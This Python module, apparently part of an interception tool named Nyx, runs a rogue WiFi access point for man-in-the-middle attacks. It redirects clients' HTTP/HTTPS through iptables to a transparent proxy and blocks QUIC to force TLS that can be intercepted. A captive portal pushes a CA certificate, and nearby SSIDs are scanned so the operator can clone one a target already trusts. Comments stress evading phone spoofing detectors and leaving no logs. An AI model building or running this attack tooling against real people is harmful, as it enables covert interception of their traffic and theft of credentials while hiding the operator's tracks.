"""WiFi Access Point / hotspot mode — the ultimate MITM bypass.

When a laptop turns its WiFi card into an Access Point, the target phone
connects to *us* and we become the legitimate DHCP server + gateway. There
is nothing to spoof — no ARP flooding, no NDP poisoning, no DHCP race. The
target simply routes through us the way it would through any router, so
Android/Samsung's "suspicious activity" detectors never fire (they detect
*spoofed* responses, not a normal router).

How it works per platform:
  - Linux:  hostapd (AP) + dnsmasq (DHCP/DNS) — the classic stack.
  - Windows: `netsh wlan set hostednetwork` (legacy) or the Windows Mobile
    Hotspot API via PowerShell. Falls back gracefully if the driver does not
    support hosted network.
  - macOS:  Internet Sharing via `networksetup`.

Linux traffic path. The AP gets a /24 that does not overlap any subnet the
host already uses. Clients are NATed to the uplink, and TCP 80/443 is
redirected to the transparent proxy. The proxy listens on 127.0.0.1 only, so
the rules DNAT the traffic to the loopback address and enable
`route_localnet` on the AP interface; the proxy recovers the original
destination with SO_ORIGINAL_DST. UDP/443 (QUIC) is rejected on the AP
interface so browsers fall back to interceptable TCP/TLS.

This module is **opportunistic**: it probes the platform capabilities and
returns a clear "not supported" if the wireless driver can't do it. The MITM
UI offers AP mode as an option; if unavailable it explains why.

Trace hygiene: config files (which contain the WPA passphrase) live in a
0700 directory, are written 0600, and are deleted on stop. DNS queries are
not logged, leases are not written to disk, and hostapd does not log to
syslog. The AP still leaves radio and on-device traces; see
`docs/MITM_BEYOND_LAN.md`.
"""
import asyncio
import ipaddress
import logging
import os
import platform
import re
import shutil
import subprocess
import tempfile
from pathlib import Path

from core.proc import check_output_hidden, run_hidden
from modules.captive_portal import PROBE_HOSTS, CaptivePortal

logger = logging.getLogger(__name__)

_SSID = "Nyx"
_PASSPHRASE = "nyxmitm2026"
_SUBNET = "192.168.42.0/24"
_GATEWAY = "192.168.42.1"
_DHCP_RANGE = "192.168.42.10,192.168.42.100,12h"

# Preferred AP subnets, in order. A /24 that overlaps the uplink (or any other
# interface on the host) is skipped: two interfaces on the same subnet make
# the return route ambiguous and break the AP for every client.
_SUBNET_CANDIDATES = (
    "192.168.42.0/24",
    "10.42.42.0/24",
    "172.30.42.0/24",
    "192.168.77.0/24",
)

# These values reach shell-adjacent calls (netsh) and generated hostapd.conf
# lines. They are validated at the API boundary AND here, so the manager is
# safe even when someone constructs it directly from a script or a plugin.
# - SSID: printable ASCII except the double quote (would break netsh quoting);
#   no CR/LF/NUL (would inject hostapd.conf directives on Linux).
# - Passphrase: WPA requires 8-63 chars; restricting the alphabet also keeps
#   the value out of shell/config metacharacters.
_SSID_RE = re.compile(r'^[^\x00-\x1f\x7f"]{1,32}$')
_PASSPHRASE_RE = re.compile(r"^[A-Za-z0-9!@#$%^&*._-]{8,63}$")
_IFACE_RE = re.compile(r"^[A-Za-z0-9_.:-]{1,32}$")
_MAC_RE = re.compile(r"^[0-9A-Fa-f]{2}(:[0-9A-Fa-f]{2}){5}$")


def validate_mac_list(macs: list[str]) -> list[str]:
    """Normalise and validate an AP target allowlist.

    An empty allowlist is rejected by the manager: a target-scoped AP that
    accepts everyone is exactly the unethical-by-default behaviour this
    feature is supposed to remove.
    """
    cleaned = []
    for mac in macs or []:
        value = str(mac).strip().upper()
        if not _MAC_RE.match(value):
            raise ValueError(f"Invalid MAC address in AP allowlist: {mac!r}")
        if value not in cleaned:
            cleaned.append(value)
    return cleaned


def validate_ssid(value: str) -> str:
    if not isinstance(value, str) or not _SSID_RE.match(value):
        raise ValueError(
            "SSID must be 1-32 printable characters and must not contain "
            "quotes or control characters"
        )
    return value


def validate_passphrase(value: str) -> str:
    if not isinstance(value, str) or not _PASSPHRASE_RE.match(value):
        raise ValueError(
            "WPA passphrase must be 8-63 characters from "
            "[A-Za-z0-9!@#$%^&*._-]"
        )
    return value


def validate_iface(value: str) -> str:
    if not isinstance(value, str) or not _IFACE_RE.match(value):
        raise ValueError(f"Unsafe network interface name: {value!r}")
    return value


def _gateway_for(subnet: str) -> str:
    network = ipaddress.IPv4Network(subnet, strict=False)
    return str(network.network_address + 1)


def _dhcp_range_for(subnet: str) -> str:
    network = ipaddress.IPv4Network(subnet, strict=False)
    return f"{network.network_address + 10},{network.network_address + 100},12h"


class WiFiAPError(Exception):
    """Raised when AP mode cannot be started on this platform."""


def _platform() -> str:
    return platform.system().lower()


def _hosted_network_supported(output: str) -> bool:
    """Read the hosted-network line on localized Windows builds."""
    for line in output.splitlines():
        key, _sep, value = line.partition(":")
        key = key.strip().lower()
        if "hosted network supported" in key or "rete ospitata supportata" in key:
            return value.strip().lower() in {"yes", "sì", "si"}
    return False


def _write_private(path: str, text: str) -> None:
    """Write a file only the owner can read (it holds the WPA passphrase)."""
    fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    with os.fdopen(fd, "w", encoding="utf-8") as handle:
        handle.write(text)
    try:
        os.chmod(path, 0o600)
    except OSError:
        # Best effort: Windows ACLs ignore POSIX modes, and the file lives in
        # a per-user temp directory there.
        pass


def is_supported() -> dict:
    """Probe whether AP mode is possible on this machine.

    Returns a dict with ``supported`` bool and a human-readable ``reason``.
    """
    sys_platform = _platform()
    if sys_platform == "linux":
        missing = [
            name for name in ("hostapd", "dnsmasq", "iptables")
            if not shutil.which(name)
        ]
        if not missing:
            return {"supported": True, "reason": "hostapd + dnsmasq + iptables available"}
        return {
            "supported": False,
            "reason": "Linux AP mode requires hostapd + dnsmasq + iptables. "
            f"Missing: {', '.join(missing)}. Install: sudo apt install "
            "hostapd dnsmasq iptables",
        }
    if sys_platform == "windows":
        # Probe hostednetwork support via netsh (works on most Intel/Realtek).
        try:
            out = check_output_hidden(
                ["netsh", "wlan", "show", "drivers"], shell=False, timeout=8,
                stderr=subprocess.DEVNULL,
            ).decode("utf-8", errors="replace")
            if _hosted_network_supported(out):
                return {"supported": True, "reason": "Windows hosted network available"}
            return {
                "supported": False,
                "reason": "Wireless driver does not support hosted network. "
                "Use Windows 'Mobile Hotspot' manually, or use Linux with hostapd.",
            }
        except Exception as e:
            return {"supported": False, "reason": f"Could not probe: {e}"}
    if sys_platform == "darwin":
        # start() cannot enable Internet Sharing without user interaction.
        # Report it as unsupported instead of offering a mode that always
        # fails after the operator clicks Start.
        return {
            "supported": False,
            "reason": "macOS requires manual Internet Sharing setup in "
            "System Settings; Nyx cannot start the AP automatically.",
        }
    return {"supported": False, "reason": f"Unsupported platform: {sys_platform}"}


class WiFiAPManager:
    """Start/stop a rogue access point with DHCP so targets route through us."""

    def __init__(
        self,
        ssid: str = _SSID,
        passphrase: str = _PASSPHRASE,
        allowed_macs: list[str] | None = None,
        open_network: bool = False,
        captive_portal: bool = True,
    ):
        try:
            self.ssid = validate_ssid(ssid)
            self.open_network = bool(open_network)
            # An open AP has no passphrase to validate. A closed one must have
            # a real WPA key: hostapd would otherwise start an open network
            # that the UI did not ask for.
            self.passphrase = (
                "" if self.open_network else validate_passphrase(passphrase)
            )
            self.allowed_macs = (
                None if allowed_macs is None else validate_mac_list(allowed_macs)
            )
        except ValueError as exc:
            raise WiFiAPError(str(exc)) from exc
        if self.allowed_macs == []:
            raise WiFiAPError(
                "Refusing to start a target-scoped AP with an empty allowlist"
            )
        self._subnet = _SUBNET
        self._gateway = _GATEWAY
        self._dhcp_range = _DHCP_RANGE
        self._accept_file: str | None = None
        self._running = False
        self._started = False
        self._proc: subprocess.Popen | None = None
        self._dnsmasq_proc: subprocess.Popen | None = None
        self._hostapd_conf: str | None = None
        self._dnsmasq_conf: str | None = None
        self._tmpdir: str | None = None
        self._iface: str | None = None
        self._uplink: str | None = None
        self._ip_forward_before: str | None = None
        self._route_localnet_path: Path | None = None
        self._route_localnet_before: str = "0"
        self._nat_rules: list[list[str]] = []
        self.captive_portal = bool(captive_portal)
        self._portal: CaptivePortal | None = None

    @property
    def subnet(self) -> str:
        return self._subnet

    @property
    def gateway(self) -> str:
        return self._gateway

    @property
    def dhcp_range(self) -> str:
        return self._dhcp_range

    @property
    def portal_url(self) -> str | None:
        """Sign-in page the AP client opens, or None when the portal is off."""
        if self._portal is not None and self._portal.running:
            return self._portal.url
        return None

    def _start_portal(self) -> bool:
        """Serve the sign-in page on the AP gateway. Best effort."""
        if not self.captive_portal:
            return False
        portal = CaptivePortal(gateway=self._gateway, ssid=self.ssid)
        if not portal.start():
            return False
        self._portal = portal
        return True

    def _stop_portal(self) -> None:
        if self._portal is not None:
            self._portal.stop()
            self._portal = None
    async def start(self) -> dict:
        """Start the AP. Returns status dict. Raises WiFiAPError on failure."""
        sys_platform = _platform()
        if sys_platform == "linux":
            return await self._start_linux()
        if sys_platform == "windows":
            return await self._start_windows()
        if sys_platform == "darwin":
            raise WiFiAPError(
                "macOS AP mode requires manual Internet Sharing setup."
            )
        raise WiFiAPError(f"Unsupported platform: {sys_platform}")

    async def stop(self) -> None:
        """Tear down the AP and restore the interface."""
        self._running = False
        was_started = self._started
        self._started = False
        self._stop_portal()
        if self._proc:
            try:
                self._proc.terminate()
                await asyncio.wait_for(asyncio.to_thread(self._proc.wait), timeout=5)
            except Exception:
                try:
                    self._proc.kill()
                except Exception:
                    pass
            self._proc = None
        if self._dnsmasq_proc:
            try:
                self._dnsmasq_proc.terminate()
                await asyncio.wait_for(
                    asyncio.to_thread(self._dnsmasq_proc.wait), timeout=5
                )
            except Exception:
                try:
                    self._dnsmasq_proc.kill()
                except Exception:
                    pass
            self._dnsmasq_proc = None

        # NAT/redirect rules are separate from the address/forwarding cleanup:
        # remove them even if the process stop above failed.
        for rule in reversed(self._nat_rules):
            try:
                subprocess.run(
                    self._rule_with(rule, "-D"),
                    shell=False, timeout=10, capture_output=True,
                )
            except Exception:
                pass
        self._nat_rules = []

        sys_platform = _platform()
        try:
            if sys_platform == "windows" and was_started:
                # Do not stop a hosted network that another application owns.
                run_hidden(
                    ["netsh", "wlan", "stop", "hostednetwork"],
                    shell=False, timeout=10, capture_output=True,
                )
            elif sys_platform == "linux" and was_started:
                # Only our own Popen objects are terminated above. Never run
                # pkill -f hostapd/dnsmasq: that kills unrelated AP services
                # the operator may be running on the same machine.
                if self._iface:
                    subprocess.run(
                        ["ip", "addr", "del", f"{self._gateway}/24", "dev", self._iface],
                        shell=False, timeout=10, capture_output=True,
                    )
                if self._ip_forward_before == "0":
                    subprocess.run(
                        ["sysctl", "-w", "net.ipv4.ip_forward=0"],
                        shell=False, timeout=10, capture_output=True,
                    )
                if self._route_localnet_path is not None and self._route_localnet_before == "0":
                    try:
                        self._route_localnet_path.write_text("0")
                    except OSError:
                        logger.debug("Could not restore route_localnet", exc_info=True)
        except Exception:
            pass

        # Remove the private config directory (hostapd.conf holds the
        # passphrase) and forget every interface-specific value.
        if self._tmpdir:
            shutil.rmtree(self._tmpdir, ignore_errors=True)
        self._tmpdir = None
        self._accept_file = None
        self._hostapd_conf = None
        self._dnsmasq_conf = None
        self._iface = None
        self._uplink = None
        self._ip_forward_before = None
        self._route_localnet_path = None
        self._route_localnet_before = "0"
        self._subnet = _SUBNET
        self._gateway = _GATEWAY
        self._dhcp_range = _DHCP_RANGE
        logger.info("WiFi AP stopped")

    async def _start_linux(self) -> dict:
        """hostapd + dnsmasq on Linux. Requires root."""
        if os.geteuid() != 0:
            raise WiFiAPError(
                "Linux AP mode requires root. Run Nyx as root (sudo)."
            )
        missing = [
            name for name in ("hostapd", "dnsmasq", "iptables")
            if not shutil.which(name)
        ]
        if missing:
            raise WiFiAPError(
                "Linux AP mode requires hostapd + dnsmasq + iptables. "
                f"Missing: {', '.join(missing)}"
            )
        uplink = self._find_uplink_iface()
        if not uplink:
            raise WiFiAPError(
                "No default-route uplink found; AP mode cannot share internet"
            )
        uplink = validate_iface(uplink)
        # Pick the wireless interface that is NOT the uplink: on a laptop with
        # one internal card and one USB adapter, the internal card usually
        # carries the internet connection and cannot host the AP at the same
        # time. Choosing the wrong one used to fail in hostapd with a generic
        # "interface busy" error.
        iface = self._find_wifi_iface_linux(exclude=uplink)
        if not iface:
            raise WiFiAPError(
                f"The only WiFi interface ({uplink}) carries the default route. "
                "Use a second WiFi adapter (USB) in AP mode, or use ARP/DHCP "
                "spoofing on the existing network."
            )
        iface = validate_iface(iface)
        self._iface = iface
        self._uplink = uplink

        # A /24 that overlaps the uplink breaks return routing for every AP
        # client (the host would route the AP subnet out of the uplink).
        self._subnet = self._pick_subnet()
        self._gateway = _gateway_for(self._subnet)
        self._dhcp_range = _dhcp_range_for(self._subnet)

        try:
            self._ip_forward_before = Path(
                "/proc/sys/net/ipv4/ip_forward"
            ).read_text().strip()
        except OSError:
            self._ip_forward_before = None
        self._route_localnet_path = Path(
            f"/proc/sys/net/ipv4/conf/{iface}/route_localnet"
        )
        try:
            self._route_localnet_before = (
                self._route_localnet_path.read_text().strip() or "0"
            )
        except OSError:
            self._route_localnet_before = "0"

        # Private per-run directory: the config files contain the WPA
        # passphrase and must not be world-readable or at a predictable path.
        self._tmpdir = tempfile.mkdtemp(prefix="nyx-ap-")
        try:
            os.chmod(self._tmpdir, 0o700)
        except OSError:
            pass
        if self.allowed_macs is not None:
            self._accept_file = str(Path(self._tmpdir) / "hostapd.accept")
            _write_private(
                self._accept_file, "\n".join(self.allowed_macs) + "\n"
            )
        self._hostapd_conf = str(Path(self._tmpdir) / "hostapd.conf")
        _write_private(self._hostapd_conf, self._hostapd_config(iface))
        self._dnsmasq_conf = str(Path(self._tmpdir) / "dnsmasq.conf")
        _write_private(self._dnsmasq_conf, self._dnsmasq_config(iface))

        try:
            # Mark the manager as owning system state before the first
            # mutation, so a failure below runs the cleanup path.
            self._started = True
            subprocess.run(["ip", "link", "set", iface, "up"],
                           shell=False, check=True, timeout=10)
            subprocess.run(
                ["ip", "addr", "add", f"{self._gateway}/24", "dev", iface],
                shell=False, check=True, timeout=10,
            )
            subprocess.run(["sysctl", "-w", "net.ipv4.ip_forward=1"],
                           shell=False, timeout=10)
            # Allow DNAT to 127.0.0.1 on this interface (the proxy stays on
            # loopback). Required in both directions: ingress to 127/8 and
            # the reply, whose source is 127.0.0.1 until conntrack reverts it.
            try:
                self._route_localnet_path.write_text("1")
            except OSError as e:
                # Without it the DNAT to 127.0.0.1 is dropped as a martian
                # packet. Reporting a working AP here would be a lie.
                raise WiFiAPError(
                    f"Could not enable route_localnet on {iface}: {e}"
                ) from e

            self._nat_rules = self._nat_commands(
                iface, uplink, self._subnet,
                captive_portal=self.captive_portal, gateway=self._gateway,
            )
            for rule in self._nat_rules:
                subprocess.run(
                    rule, shell=False, check=True, timeout=10,
                    capture_output=True,
                )
            self._proc = subprocess.Popen(
                ["hostapd", self._hostapd_conf],
                shell=False, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            )
            # Popen only proves the fork succeeded. Catch a driver/config
            # failure here instead of reporting an AP that is not running.
            await asyncio.sleep(0.7)
            if self._proc.poll() is not None:
                raise WiFiAPError(
                    "hostapd exited immediately; the interface may be busy "
                    "or the driver may not support AP mode"
                )
            # --keep-in-foreground: without it dnsmasq daemonizes, the parent
            # exits and the health check below reports a dead AP even though
            # the daemon is running.
            self._dnsmasq_proc = subprocess.Popen(
                self._dnsmasq_command(),
                shell=False, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            )
            await asyncio.sleep(0.3)
            if self._dnsmasq_proc.poll() is not None:
                raise WiFiAPError(
                    "dnsmasq exited immediately; UDP/53 or UDP/67 may be in use"
                )
            portal_ready = self._start_portal()
            self._running = True
            return {
                "status": "ok",
                "mode": "wifi-ap",
                "ssid": self.ssid,
                "open_network": self.open_network,
                "gateway": self._gateway,
                "subnet": self._subnet,
                "dhcp_range": self._dhcp_range,
                "captive_portal": self.portal_url,
                "captive_portal_ready": portal_ready,
                "note": f"Target joins '{self.ssid}' — no spoofing. "
                "HTTP/HTTPS is redirected to the transparent proxy "
                "automatically. A device that saved this SSID joins on its "
                "own; a new SSID always needs one manual selection.",
            }
        except Exception as e:
            await self.stop()
            if isinstance(e, WiFiAPError):
                raise
            raise WiFiAPError(f"Linux AP start failed: {e}")

    def _hostapd_config(self, iface: str) -> str:
        """Render hostapd.conf. Pure function: easy to assert in tests."""
        lines = [
            f"interface={iface}",
            f"ssid={self.ssid}",
            "hw_mode=g",
            "channel=6",
            "wmm_enabled=0",
            "ap_isolate=1",
            # Do not log the SSID/BSSID/associations to syslog: the AP is a
            # lab tool and the local log would be another trace.
            "logger_syslog=0",
            "macaddr_acl=1" if self.allowed_macs is not None else "macaddr_acl=0",
        ]
        if self.allowed_macs is not None:
            lines.append(
                f"accept_mac_file={self._accept_file or self._default_accept_file()}"
            )
        lines += ["auth_algs=1", "ignore_broadcast_ssid=0"]
        if not self.open_network:
            lines += [
                "wpa=2",
                f"wpa_passphrase={self.passphrase}",
                "wpa_key_mgmt=WPA-PSK",
                "wpa_pairwise=TKIP",
                "rsn_pairwise=CCMP",
            ]
        return "\n".join(lines) + "\n"

    def _dnsmasq_config(self, iface: str) -> str:
        """Render dnsmasq.conf, including the DHCP allowlist when scoped."""
        # Let dnsmasq use the host resolver. "no-resolv" plus server=gateway
        # makes dnsmasq forward to itself, so DNS never resolves for clients.
        # No query log and no lease file: both would leave a record of the
        # clients on disk.
        lines = [
            f"interface={iface}",
            "bind-interfaces",
            f"dhcp-range={self._dhcp_range}",
            f"dhcp-option=3,{self._gateway}",
            f"dhcp-option=6,{self._gateway}",
            "dhcp-authoritative",
            "dhcp-leasefile=/dev/null",
        ]
        if self.allowed_macs is not None:
            lines.append("dhcp-ignore=tag:!known")
            lines += [f"dhcp-host={mac}" for mac in self.allowed_macs]
        if self.captive_portal:
            # Point the OS captive-portal probes at the gateway. Only these
            # names are hijacked: normal DNS keeps working, and normal HTTP/HTTPS
            # still goes through the transparent proxy.
            lines += [
                f"address=/{host}/{self._gateway}" for host in sorted(PROBE_HOSTS)
            ]
        return "\n".join(lines) + "\n"

    def _dnsmasq_command(self) -> list[str]:
        """argv for dnsmasq. Kept in one place so tests can assert -k."""
        return [
            "dnsmasq",
            "--keep-in-foreground",
            f"--conf-file={self._dnsmasq_conf}",
        ]

    @staticmethod
    def _default_accept_file() -> str:
        return str(Path(tempfile.gettempdir()) / "nyx_hostapd_accept.conf")

    async def _start_windows(self) -> dict:
        """Windows hosted network (netsh). Requires Administrator."""
        if self.allowed_macs is not None:
            raise WiFiAPError(
                "A target-scoped AP needs hostapd MAC filtering, which the "
                "Windows hosted-network API does not expose. Use Linux."
            )
        if self.open_network:
            raise WiFiAPError(
                "An open AP needs hostapd, which the Windows hosted-network "
                "API does not expose. Use Linux for an open network clone."
            )
        try:
            # Set the SSID/passphrase and start
            # Argument list + shell=False: an SSID can no longer break out of
            # the quoting and become a command (SEC-01).
            run_hidden(
                ["netsh", "wlan", "set", "hostednetwork", "mode=allow",
                 f"ssid={self.ssid}", f"key={self.passphrase}"],
                shell=False, check=True, timeout=15, capture_output=True,
            )
            # The hosted-network settings now belong to this manager; a
            # failure on the start call must stop them again.
            self._started = True
            run_hidden(
                ["netsh", "wlan", "start", "hostednetwork"],
                shell=False, check=True, timeout=15, capture_output=True,
            )
            # Windows ICS always uses 192.168.137.1. The portal is best effort:
            # ICS may still be disabled, and then there is no address to bind.
            self._gateway = "192.168.137.1"
            portal_ready = self._start_portal()
            self._running = True
            return {
                "status": "ok",
                "mode": "wifi-ap",
                "ssid": self.ssid,
                "open_network": self.open_network,
                "gateway": "192.168.137.1",  # Windows default ICS gateway
                "dhcp_range": "192.168.137.10-192.168.137.100",
                "captive_portal": self.portal_url,
                "captive_portal_ready": portal_ready,
                "note": f"Target connects to '{self.ssid}'. Windows Internet "
                "Connection Sharing (ICS) must be enabled on the WiFi adapter "
                "(Control Panel > Network > Adapter > Sharing).",
            }
        except subprocess.CalledProcessError as e:
            await self.stop()
            raise WiFiAPError(
                f"Windows hosted network failed (driver may not support it): {e}"
            )
        except Exception as e:
            await self.stop()
            raise WiFiAPError(f"Windows AP start failed: {e}")

    @staticmethod
    def _rule_with(rule: list[str], action: str) -> list[str]:
        """Turn an -A rule into the matching -D rule (same match fields)."""
        return [action if part == "-A" else part for part in rule]

    @staticmethod
    def _net_commands(
        ap_iface: str,
        uplink: str,
        subnet: str,
        proxy_port: int | None = None,
        captive_portal: bool = False,
        gateway: str | None = None,
    ) -> list[list[str]]:
        """NAT, forwarding, redirect and QUIC rules for the AP subnet."""
        if proxy_port is None:
            # Imported lazily: the engine pulls in mitmproxy, and the offline
            # netns test passes an explicit port so it does not need that.
            from core.proxy.engine import TRANSPARENT_PORT

            proxy_port = TRANSPARENT_PORT
        redirect = str(proxy_port)
        portal_rules: list[list[str]] = []
        if captive_portal:
            portal_ip = gateway or _gateway_for(subnet)
            # The portal listens on the gateway itself. Without these ACCEPTs
            # the DNAT below would send the sign-in page to the proxy, and the
            # target would never see the CA install link.
            portal_rules = [
                ["iptables", "-t", "nat", "-A", "PREROUTING", "-i", ap_iface,
                 "-d", portal_ip, "-p", "tcp", "--dport", "80", "-j", "ACCEPT"],
                ["iptables", "-A", "INPUT", "-i", ap_iface, "-p", "tcp",
                 "--dport", "80", "-j", "ACCEPT"],
            ]
        return [
            # Masquerade AP traffic that leaves through the uplink. The old
            # "! -o uplink" form did the opposite: it NATed every other route
            # and let the clients' private source reach the internet, which
            # routers drop. The netns test catches exactly this.
            ["iptables", "-t", "nat", "-A", "POSTROUTING", "-s", subnet,
             "-o", uplink, "-j", "MASQUERADE"],
            # QUIC cannot be intercepted; reject it so browsers fall back to
            # TCP/TLS quickly instead of timing out. It must come BEFORE the
            # generic ACCEPT below, otherwise the ACCEPT lets UDP/443 pass.
            ["iptables", "-A", "FORWARD", "-i", ap_iface, "-p", "udp",
             "--dport", "443", "-j", "REJECT", "--reject-with",
             "icmp-port-unreachable"],
            ["iptables", "-A", "FORWARD", "-i", ap_iface, "-o", uplink,
             "-j", "ACCEPT"],
            ["iptables", "-A", "FORWARD", "-i", uplink, "-o", ap_iface,
             "-m", "conntrack", "--ctstate", "RELATED,ESTABLISHED",
             "-j", "ACCEPT"],
            # The DNATed connection is delivered locally, so it passes INPUT,
            # not FORWARD. A default-deny INPUT (ufw) would drop it.
            ["iptables", "-A", "INPUT", "-i", ap_iface, "-p", "tcp",
             "--dport", redirect, "-j", "ACCEPT"],
            # Keep the gateway's own port 80 local (captive portal) before the
            # catch-all DNAT below. Empty list when the portal is disabled.
            *portal_rules,
            # DNAT to loopback: the proxy keeps listening on 127.0.0.1, and
            # SO_ORIGINAL_DST gives it the destination the client asked for.
            ["iptables", "-t", "nat", "-A", "PREROUTING", "-i", ap_iface,
             "-p", "tcp", "--dport", "80", "-j", "DNAT",
             "--to-destination", f"127.0.0.1:{redirect}"],
            ["iptables", "-t", "nat", "-A", "PREROUTING", "-i", ap_iface,
             "-p", "tcp", "--dport", "443", "-j", "DNAT",
             "--to-destination", f"127.0.0.1:{redirect}"],
        ]

    @staticmethod
    def _nat_commands(
        ap_iface: str,
        uplink: str,
        subnet: str = _SUBNET,
        proxy_port: int | None = None,
        captive_portal: bool = False,
        gateway: str | None = None,
    ) -> list[list[str]]:
        """Backward-compatible wrapper around :meth:`_net_commands`.

        ``proxy_port`` is only used by the network-namespace test, which needs
        a free port; the product always uses TRANSPARENT_PORT.
        """
        return WiFiAPManager._net_commands(
            ap_iface, uplink, subnet, proxy_port, captive_portal, gateway
        )

    @staticmethod
    def _find_uplink_iface() -> str | None:
        """Return the interface that carries the default route."""
        try:
            out = check_output_hidden(
                ["ip", "route", "show", "default"], shell=False, timeout=5
            ).decode()
            for line in out.splitlines():
                fields = line.split()
                if "dev" in fields:
                    return fields[fields.index("dev") + 1]
        except Exception as e:
            logger.debug("Uplink detection failed: %s", e)
        return None

    @staticmethod
    def _find_wifi_iface_linux(exclude: str | None = None) -> str | None:
        """Find a WiFi interface (wlan0, wlpXsY) on Linux.

        ``exclude`` skips the interface that carries the uplink, which cannot
        be the AP on the same card.
        """
        try:
            for iface in sorted(os.listdir("/sys/class/net")):
                if iface.startswith(("wlan", "wl", "wlp", "wifi")) and iface != exclude:
                    return iface
            # Fallback: iw dev, without a shell pipeline.
            out = check_output_hidden(
                ["iw", "dev"], shell=False, timeout=5
            ).decode()
            for line in out.splitlines():
                fields = line.strip().split()
                if len(fields) >= 2 and fields[0] == "Interface":
                    if fields[1] != exclude:
                        return fields[1]
        except Exception as e:
            logger.debug("WiFi iface detection failed: %s", e)
        return None

    @staticmethod
    def _host_ipv4_networks() -> list[ipaddress.IPv4Network]:
        """Every IPv4 subnet already configured on the host."""
        networks: list[ipaddress.IPv4Network] = []
        try:
            out = check_output_hidden(
                ["ip", "-o", "-4", "addr", "show"], shell=False, timeout=5
            ).decode()
            for line in out.splitlines():
                fields = line.split()
                if "inet" not in fields:
                    continue
                try:
                    networks.append(
                        ipaddress.IPv4Network(
                            fields[fields.index("inet") + 1], strict=False
                        )
                    )
                except (ValueError, IndexError):
                    continue
        except Exception as e:
            logger.debug("Host subnet detection failed: %s", e)
        return networks

    @classmethod
    def _pick_subnet(
        cls, in_use: list[ipaddress.IPv4Network] | None = None
    ) -> str:
        """Return a /24 that does not overlap any host interface.

        Same-subnet AP + uplink is the classic cause of "the AP works but the
        clients have no internet": the return route for the AP subnet leaves
        through the uplink. Prefer the documented candidates, then scan
        10.200.0.0/16.
        """
        occupied = cls._host_ipv4_networks() if in_use is None else in_use
        candidates = list(_SUBNET_CANDIDATES)
        candidates += [f"10.200.{third}.0/24" for third in range(256)]
        for candidate in candidates:
            network = ipaddress.IPv4Network(candidate, strict=False)
            if not any(network.overlaps(other) for other in occupied):
                return candidate
        raise WiFiAPError(
            "No free /24 subnet found for the AP: every candidate overlaps "
            "an interface on this host."
        )


def _signal_percent(dbm: float | None) -> int | None:
    """Normalise dBm to 0-100 so Linux and Windows entries compare."""
    if dbm is None:
        return None
    return max(0, min(100, int(2 * (dbm + 100))))


def _security_from_text(text: str) -> str:
    upper = text.upper()
    if "SAE" in upper or "WPA3" in upper:
        return "wpa3"
    if "WPA2" in upper or "RSN" in upper:
        return "wpa2"
    if "WPA" in upper:
        return "wpa"
    if "WEP" in upper:
        return "wep"
    return "open"


def parse_iw_scan(text: str) -> list[dict]:
    """Parse ``iw dev <iface> scan`` into a small network list.

    Pure function: the parser is unit-tested without a WiFi card.
    """
    networks: dict[str, dict] = {}
    for block in re.split(r"\n(?=BSS )", text):
        if not block.lstrip().startswith("BSS "):
            continue
        ssid = None
        dbm = None
        for line in block.splitlines():
            stripped = line.strip()
            if stripped.startswith("SSID:"):
                ssid = stripped[len("SSID:"):].strip()
            elif stripped.startswith("signal:"):
                match = re.search(r"(-?\d+(?:\.\d+)?)", stripped)
                if match:
                    dbm = float(match.group(1))
        if not ssid or ssid.startswith("\\x00"):
            continue
        security = _security_from_text(block)
        entry = {
            "ssid": ssid,
            "security": security,
            "signal": _signal_percent(dbm),
        }
        previous = networks.get(ssid)
        if previous is None or (entry["signal"] or 0) > (previous["signal"] or 0):
            networks[ssid] = entry
    return sorted(networks.values(), key=lambda n: n["signal"] or 0, reverse=True)


def parse_netsh_networks(text: str) -> list[dict]:
    """Parse ``netsh wlan show networks mode=bssid`` (localized-safe keys)."""
    networks: dict[str, dict] = {}
    current: dict | None = None
    for line in text.splitlines():
        stripped = line.strip()
        if stripped.upper().startswith("SSID ") and ":" in stripped:
            name = stripped.split(":", 1)[1].strip()
            if not name:
                current = None
                continue
            current = {"ssid": name, "security": "open", "signal": None}
            networks[name] = current
            continue
        if current is None or ":" not in stripped:
            continue
        key, value = stripped.split(":", 1)
        key = key.strip().lower()
        value = value.strip()
        if key in ("authentication", "autenticazione"):
            current["security"] = _security_from_text(value)
        elif key in ("signal", "segnale"):
            match = re.search(r"(\d+)", value)
            if match:
                current["signal"] = max(0, min(100, int(match.group(1))))
    return sorted(
        (n for n in networks.values() if n["ssid"]),
        key=lambda n: n["signal"] or 0,
        reverse=True,
    )


def scan_visible_networks() -> dict:
    """List nearby SSIDs so the operator can clone one the target knows.

    A device only joins a network it already saved. The scan gives the
    operator the SSID (and its security type) to clone; Nyx never joins or
    connects to those networks itself.
    """
    sys_platform = _platform()
    if sys_platform == "linux":
        iface = WiFiAPManager._find_wifi_iface_linux()
        if not iface:
            return {
                "networks": [],
                "interface": None,
                "error": "No WiFi interface found on this host",
            }
        try:
            out = check_output_hidden(
                ["iw", "dev", iface, "scan"], shell=False, timeout=20,
                stderr=subprocess.DEVNULL,
            ).decode("utf-8", errors="replace")
        except Exception as e:
            return {
                "networks": [],
                "interface": iface,
                "error": f"WiFi scan failed: {e}",
            }
        return {
            "networks": parse_iw_scan(out),
            "interface": iface,
            "error": None,
        }
    if sys_platform == "windows":
        try:
            out = check_output_hidden(
                ["netsh", "wlan", "show", "networks", "mode=bssid"],
                shell=False, timeout=20, stderr=subprocess.DEVNULL,
            ).decode("utf-8", errors="replace")
        except Exception as e:
            return {
                "networks": [],
                "interface": None,
                "error": f"WiFi scan failed: {e}",
            }
        return {
            "networks": parse_netsh_networks(out),
            "interface": None,
            "error": None,
        }
    return {
        "networks": [],
        "interface": None,
        "error": f"WiFi scan is not supported on {sys_platform}",
    }
